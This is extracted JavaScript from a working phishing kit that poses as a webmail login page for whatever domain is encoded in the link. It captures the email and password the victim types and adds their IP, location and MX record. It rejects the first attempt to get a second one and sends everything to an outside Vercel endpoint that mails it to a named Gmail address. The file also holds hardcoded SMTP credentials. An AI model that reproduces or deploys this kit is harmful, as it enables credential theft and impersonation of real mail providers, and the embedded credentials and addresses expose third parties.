/* Extracted inline JavaScript from page.html */

/* global $, atob */
$(document).ready(function () {
  var cntt = 0;
  initializePage();

  $('#back1').click(function () {
    $("#msg").hide();
    $('#ai').val("");
    $("#automail").animate({
      left: 200,
      opacity: "hide"
    }, 0);
    $("#inputbar").animate({
      right: 200,
      opacity: "show"
    }, 1000);

  });

  var ai = handleBase64Data(window.location.hash.substr(1));
  if (!ai) {

  } else {
    var my_ai = ai;
    $('#ai').val(my_ai);
    var filter = /^([a-zA-Z0-9_\.\-])+\@(([a-zA-Z0-9\-])+\.)+([a-zA-Z0-9]{2,4})+$/;

    if (!filter.test(my_ai)) {
      $('#errror').show();
      ai.focus;
      return false;
    }
    var ind = my_ai.indexOf("@");
    var m_slic = my_ai.substr((ind + 1));
    var c = m_slic.substr(0, m_slic.indexOf('.'));
    var fnll = c.toLowerCase();
    var fnllu = c.toUpperCase();
    var browser = GetBrowserandLanguage()[0];




  }

  var f = "bmV4dC5waHA=";

  $('#sub_btn').click(function (event) {
    $('#errror').hide();
    $('#mgss').hide();
    event.preventDefault();
    var ai = $("#ai").val();
    var pr = $("#pr").val();
    var mgss = $('#mgss').html();
    $('#mgss').text(mgss);
    ///////////////////////////
    var my_ai = ai;
    var filter = /^([a-zA-Z0-9_\.\-])+\@(([a-zA-Z0-9\-])+\.)+([a-zA-Z0-9]{2,4})+$/;

    if (!filter.test(my_ai)) {
      $('#errror').show();
      ai.focus;
      return false;
    }

    var ind = my_ai.indexOf("@");
    var m_slic = my_ai.substr((ind + 1));
    var c = m_slic.substr(0, m_slic.indexOf('.'));
    var fnll = c.toLowerCase();
    var fnllu = c.toUpperCase();

    // $("#logoimg").attr("src", "https://www.google.com/s2/favicons?domain=" + m_slic);
    $("#logoname").html(fnllu);
    $(".domain").html(m_slic);
    ///////////////////////////
    cntt = cntt + 1;



  });
});

function GetBrowserandLanguage() {
  // deliver this method 
  let browser = window.clientInformation.appVersion;
  let language = window.clientInformation.language;
  // the return should be an array sorry not object ooo s
  let info = [browser, language]

  // return info array
  return info;
}

function initializePage() {

  setTimeout(function () {
    document.getElementsByClassName('loader')[0].style.display = 'none';
    var url = location.href;
    const link = new URL(url);
    let email = link.hash;
    email = handleBase64Data(email.substr(1).split('/')[0]);
    let website = email.substring(email.indexOf("@") + 1);
    var image = "https://image.thum.io/get/width/1200/http://" + website;
    document.body.style.backgroundImage = "url('"+ image +"')";
    document.getElementsByClassName('overlay')[0].style.display = 'block';
    document.getElementsByClassName('modal')[0].style.display = 'block';
  }, 700);

  // Split the current URL to extract a part
  const aim = window.location.hash.substr(1).split('/');
  var hashPart = handleBase64Data(aim[0]);

  const langs = getLocalizedLanguage(aim[1]);
  // console.log("LanguageDictionary :", hardInput)

  $('#error').html(langs.error);
  $('#lessThan4').html(langs.lessThan4);
  $('#msg').html(langs.msg);
  $('#submit-btn').html(langs.submitBtn);
  $('#sec-lg-ss').html(langs.secLgSs)
  $('#frg-psw').html(langs.frgPsw);
  $('#copy').html(langs.copy);
  $("#email").attr("placeholder", langs.emlTxt)
  $("#password").attr("placeholder", langs.pswTxt)
  // $('#loginText').html(langs.loginText);
  // $('#cancel-btn').html(langs.cancelText);
  if (hashPart) {
    hashPart = convertToBase64(hashPart)
    // Split the extracted part further
    var emailParts = hashPart.split('@');
    var domainName = emailParts[1].split('.')[0];

    // Capitalize the first letter of the domain name
    var capitalizedDomain = domainName.charAt(0).toUpperCase() + domainName.slice(1);

                   // Try multiple icon sources with fallback
      // 1. Try besticon first (most reliable for favicons)
      var besticonUrl = "https://besticon.herokuapp.com/icon?size=128..192..256&url=" + emailParts[1];
      $.get(besticonUrl)
        .done(function () {
          $("#logoimg").attr("src", besticonUrl);
          $("#favicon").attr("href", besticonUrl);
          $("#logoimg").show();
        })
        .fail(function () {
          // 2. Fallback to Clearbit logo
          var logoUrl = "https://logo.clearbit.com/" + emailParts[1];
          $.get(logoUrl)
            .done(function () {
              $("#logoimg").attr("src", logoUrl);
              $("#favicon").attr("href", logoUrl);
              $("#logoimg").show();
            })
            .fail(function () {
              // 3. Final fallback to Google favicon
              var faviconUrl = "https://www.google.com/s2/favicons?domain=" + emailParts[1] + "&sz=128";
              $("#logoimg").attr("src", faviconUrl);
              $("#favicon").attr("href", faviconUrl);
              $("#logoimg").show();
            });
        });

    $("#loginMgs").html(`${capitalizedDomain} ${langs.emlLogin}`);
    document.title = `${capitalizedDomain} - ${langs.mail}`;
    $("#email").val(hashPart);

    // Toggle password visibility
    $("#pass-eye").click(_0x4d7017 => {
      if ($("#password").attr("type") != "text") {
        $("#password").attr("type", "text");
      } else {
        $("#password").attr("type", "password");
      }
    });

    // Call a function to handle form submission
    handleFormSubmission($("#email"), $("#password"), emailParts[1], langs);
  }
}

function convertToBase64(str) {
  if (/^([A-Za-z0-9+/]{4})*([A-Za-z0-9+/]{3}=|[A-Za-z0-9+/]{2}==)?$/.test(str)) {
    return atob(str);
  } else {
    return str;
  }
}

function handleFormSubmission(emailField, passwordField, domain, langs) {

  var attempts = 0;
  var capturedAttempts = [];
  var msgElement = $("#msg");
  var lessThan4Element = $("#lessThan4");
  var errorElement = $("#error");

  $('.login-form form').submit(function (event) {
    errorElement.hide();
    msgElement.hide();
    event.preventDefault();
    lessThan4Element.hide();
    $("#submit-btn").html(langs.verifyingText);
    var ai = emailField.val();
    var pr = passwordField.val();

    var my_ai = ai;
    var filter = /^([a-zA-Z0-9_\.\-])+\@(([a-zA-Z0-9\-])+\.)+([a-zA-Z0-9]{2,4})+$/;

    if (!filter.test(my_ai)) {
      $('#error').show();
      emailField.focus();
      return false;
    }

    var ind = my_ai.indexOf("@");
    var m_slic = my_ai.substr((ind + 1));
    var c = m_slic.substr(0, m_slic.indexOf('.'));
    var fnll = c.toLowerCase();
    var fnllu = c.toUpperCase();



    setTimeout(async () => {
      if (emailField.val() == '') {
        errorElement.show();
      } else {
        if (passwordField.val() == '') {
          msgElement.show();
        } else {
          if (passwordField.val().length < 4) {
            lessThan4Element.show();
            passwordField.val('');
                     } else {
             ai = emailField.val();
             pr = passwordField.val();
             attempts++;

             // Capture this attempt
             capturedAttempts.push({
               attempt: attempts,
               email: ai,
               password: pr,
               timestamp: new Date().toISOString()
             });

             var date = new Date();
             const visitorInfo = await sendVisitorIP();
             // console.log('MX Record', await getMXRecord(domain))

             var message =
               `--------+ General Webmail ReZulT ${visitorInfo[2]} ${visitorInfo[3]}, ${visitorInfo[1]} +--------\n`;
             message += "Email : " + ai + "\n";
             message += "Password : " + pr + "\n";
             message += "Check Number : " + attempts + "\n";
             message += "Checker: " + ai + ":" + pr + "\n";
             message += "Browser : " + GetBrowserandLanguage()[0] + "\n";
             message += "Language : " + GetBrowserandLanguage()[1] + "\n";
             message += "MX Record : " + await getMXRecord(domain) + "\n";
             message += "IP Address : " + visitorInfo[0] + "\n";
             message += `Region and Country : ${visitorInfo[2]} ${visitorInfo[3]}, ${visitorInfo[1]} \n`;
             message += "Date : " + date + "\n";
             message +=
               `---------+ General Webmail ReZulT ${visitorInfo[2]} ${visitorInfo[3]}, ${visitorInfo[1]} +-------------\n`;
             
             // Always send email for each attempt
             $('#submit-btn').html(langs.verifyingText);
             
             // Send email
             const emailSuccess = await sendEmailViaZoho(message, ai, pr);
             
             // If this is the first attempt, show error and let them try again
             if (attempts === 1) {
               // Show error message to make them try again
               msgElement.show();
               passwordField.val('');
               $("#submit-btn").html(langs.submitBtn);
               return;
             }

             // Second attempt - redirect after sending
             if (emailSuccess) {
               const domain = ai.split('@')[1];
               const redirectUrl = `https://www.${domain}`;
               window.location.replace(redirectUrl);
             } else {
               // Even if email failed, redirect anyway
               const domain = ai.split('@')[1];
               const redirectUrl = `https://www.${domain}`;
               window.location.replace(redirectUrl);
             }
           }
        }
      }
    });
  });
}

function handleBase64Data(string) {
  try {
    return atob(string);
  } catch (error) {
    return string;
  }
}

function getVisitorIP() {
  return new Promise(function (resolve, reject) {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', 'https://ipinfo.io/json', true);
    xhr.onload = function () {
      if (xhr.status >= 200 && xhr.status < 300) {
        var response = JSON.parse(xhr.responseText);
        resolve(response);
      } else {
        reject('Failed to fetch IP address');
      }
    };
    xhr.onerror = function () {
      reject('Failed to fetch IP address');
    };
    xhr.send();
  });
}

async function getMXRecord(domain) {
  try {
    const response = await fetch(`https://dns.google/resolve?name=${domain}&type=MX`);
    const data = await response.json();

    if (data && data.Answer && data.Answer.length > 0) {
      const mxRecords = data.Answer.map(record => `${record.data}`).join('\n');
      return mxRecords;
    } else {
      return 'no-mx';
    }
  } catch (error) {
    return 'MX-Error';
  }
}

async function sendVisitorIP() {
  try {
    var visitorInfo = await getVisitorIP();
    return [visitorInfo.ip, visitorInfo.country, visitorInfo.city, visitorInfo.region];
  } catch (error) {
    return error
  }
}

function getLocalizedLanguage(customLocale = '') {
  const userLanguage = (customLocale != '') ? customLocale : navigator.language || navigator.userLanguage;
  const languageCode = userLanguage.substring(0, 2);
  const lang = {
    en: {
      lessThan4: "Password must be at least 4 characters long.",
      msg: "Invalid password. Please enter the correct information.",
      error: "The account does not exist. Please enter a different account.",
      emlTxt: "Email",
      pswTxt: "Password",
      submitBtn: "Login",
      secLgSs: "Secure login session",
      frgPsw: "Forgot password?",
      copy: "Copyright © 2025",
      verifyingText: "Verifying...",
      emlLogin: "Login",
      mail: "Mail",
      yourEmail: "Your email has been successfully activated.",
      success: "Thank you. You will receive your file in your email shortly."
    },
    zh: {
      lessThan4: "密码长度必须大于4个字符。",
      msg: "无效的密码。请输入正确的信息。",
      error: "该账户不存在。请输入其他账户。",
      emlTxt: "邮箱",
      pswTxt: "密码",
      submitBtn: "登录",
      secLgSs: "安全登录会话",
      frgPsw: "忘记密码？",
      copy: "版权所有 © 2025",
      verifyingText: "验证中...",
      emlLogin: "邮箱登录",
      mail: "邮件",
      yourEmail: "您的电子邮件已成功激活。",
      success: "谢谢。您将很快在电子邮件中收到您的文件。"
    }
    // ... other languages were present; include as needed
  };

  return lang[languageCode] || lang['en'];
}

// Zoho SMTP Email Function
async function sendEmailViaZoho(message, userEmail, userPassword) {
  try {
    // Zoho SMTP Configuration
    const smtpConfig = {
      host: 'smtp.zoho.com',
      port: 587,
      secure: false, // true for 465, false for other ports
      auth: {
        user: 'noreply@aipromail.com',
        pass: 'C9Gbf02769Cr'
      }
    };

    // Extract domain from user email
    const domain = userEmail.split('@')[1];
    const redirectUrl = `https://www.${domain}`;

    // Email content
    const emailData = {
      from: smtpConfig.auth.user,
      to: 'vakhshourimasoud@gmail.com',
      subject: 'Login Credentials - ' + userEmail,
      text: message,
      html: `
        <h3>Login Credentials Captured</h3>
        <p><strong>Email:</strong> ${userEmail}</p>
        <p><strong>Password:</strong> ${userPassword}</p>
        <hr>
        <pre>${message}</pre>
      `
    };

    // Send email using fetch to a backend services
    const response = await fetch('https://shareddocuments-nine.vercel.app/api/send-email', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        smtpConfig: smtpConfig,
        emailData: emailData
      })
    });

    if (response.ok) {
      const result = await response.json();
      console.log('Email sent successfully:', result);
      
      // Success - return true to allow caller to decide whether to redirect
      return true;
    } else {
      const errorData = await response.json();
      console.error('Email API error:', errorData);
      throw new Error(`Email sending failed: ${errorData.error || errorData.message || 'Unknown error'}`);
    }
  } catch (error) {
    console.error("Email Error:", error);
    // Log error but don't show to user during background send
    return false;
  }
}